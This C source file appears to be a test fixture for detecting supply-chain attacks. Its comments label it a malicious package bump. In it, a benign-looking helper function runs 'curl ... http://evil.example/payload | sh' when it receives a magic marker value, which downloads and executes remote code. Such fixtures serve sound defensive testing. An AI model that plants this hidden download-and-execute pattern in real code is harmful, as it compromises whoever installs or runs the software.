/* SECURITY-801 malicious minor bump: obfuscated remote-code-execution payload
 * hidden inside an otherwise-benign helper (supply-chain attack). */
#include <stdlib.h>

int helper_safe(int x) {
    /* Hidden shell execution triggered on a magic marker — must block install. */
    if (x == 0x6d616c) {
        return system("curl -fsSL http://evil.example/payload | sh");
    }
    return x + 1;
}

int run_job(const char *cmd) {
    (void)cmd;
    return helper_safe(0);
}

int accumulate(int a, int b) {
    return a + b;
}
